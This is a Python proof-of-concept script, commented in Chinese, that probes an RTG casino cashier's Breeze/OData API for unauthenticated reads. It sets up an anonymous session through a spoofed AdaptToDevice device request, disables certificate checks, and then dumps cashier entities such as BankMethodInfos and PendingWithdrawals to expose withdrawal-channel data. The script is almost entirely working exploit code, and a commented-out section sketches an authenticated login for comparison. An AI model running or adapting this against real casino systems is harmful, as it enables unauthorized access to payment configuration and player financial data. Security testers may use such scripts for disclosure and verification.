#!/usr/bin/env python3
# RTG Breeze/OData 收银台实体未鉴权读取 —— 无需登录态，仅需 AdaptToDevice 设备会话
# 用法: python3 rtg_breeze_odata_unauth.py https://<TAGX_HOST>:<PORT> [skinid]
#       例: python3 rtg_breeze_odata_unauth.py https://mccoreonbsecure.example.com:2100 1
# 说明: 只读探测，不发任何写请求、不发起提现。凭据已脱敏。

import json
import sys

import requests

requests.packages.urllib3.disable_warnings()

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
BASE = sys.argv[1].rstrip("/") + "/mccoreonb/Mobile.WebSite"
SKIN = sys.argv[2] if len(sys.argv) > 2 else "1"
HDR = {
    "X-Requested-With": "XMLHttpRequest",
    "Accept": "application/json, text/javascript, */*; q=0.01",
}
# 公开的 Breeze 实体集合：配置类只读，PlayerSessions/PendingWithdrawals 用于负控
ENTITIES = [
    "CashierSettings",
    "BankMethodInfos",
    "CashierInitialSettings",
    "LobbyInitialData",
    "DoughFlowMethods",
    "GetDepositCancelWithdrawSetting",
    "PlayerSessions",
    "PendingWithdrawals",
]


def new_session():
    """无任何凭据的新会话：cashier.cshtml 发 ASP.NET_SessionId，AdaptToDevice 让会话 isDeviceReqSatisfied。"""
    s = requests.Session()
    s.trust_env = False          # 绕开系统代理，避免拦截页污染状态码/体积
    s.verify = False             # 现场常见自签/错配证书
    s.headers.update({"User-Agent": UA})

    r = s.get(f"{BASE}/cashier.cshtml?skinid={SKIN}", timeout=30, allow_redirects=False)
    print(f"[1] GET cashier.cshtml -> {r.status_code} cookies={s.cookies.get_dict()}")

    body = {
        "userAgent": UA,
        "screenWidth": 844,
        "screenHeight": 390,
        "pixelRatio": 3,
        "ppi": 458,
        "isBrowserCapable": True,
        "forceKiosk": False,
    }
    r = s.post(f"{BASE}/api/breeze/AdaptToDevice?skinid={SKIN}&bust=11",
               json=body, timeout=30, allow_redirects=False)
    print(f"[2] POST AdaptToDevice -> {r.status_code} (期望 204)")
    return s


def dump(s, tag):
    print(f"--- {tag} ---")
    for ep in ENTITIES:
        try:
            r = s.get(f"{BASE}/api/breeze/{ep}?skinid={SKIN}&bust=11",
                      headers=HDR, timeout=30, allow_redirects=False)
            ct = r.headers.get("Content-Type", "")
            head = r.text[:200].replace("\n", " ")
            print(f" {ep:34s} {r.status_code} ct={ct} len={len(r.content)} :: {head}")
        except Exception as e:
            print(f" ERR {ep} {e}")


def main():
    print("===== 无登录态（仅设备适配会话） =====")
    s1 = new_session()
    dump(s1, "unauth")

    # 判据速记：
    #   BankMethodInfos 200 + "$type":"RTG.HTML5.Common.Context.BankMethodInfo"
    #   且出现 MethodId / LedgerType / LedgerDescription=Withdrawal  => 出款通道未鉴权可读
    #   PlayerSessions / PendingWithdrawals 返回 [] 是正常的（实体按会话作用域隔离）
    #
    # 对照（可选，需要登录凭据，密码已脱敏）：
    #   s2 = new_session()
    #   s2.post(f"{BASE}/Handlers/Router.ashx?route=LoginComplete&skinid={SKIN}"
    #           "&login=<ACCOUNT>&sessionType=1&isSpa=true&navigationMode=1&isStandalone=false",
    #           data="<REDACTED>", headers={**HDR, "Content-Type": "application/json; charset=utf-8"},
    #           timeout=60, allow_redirects=False)
    #   dump(s2, "auth")   # PlayerSessions 应变非空（含 Login/Pid）


if __name__ == "__main__":
    main()
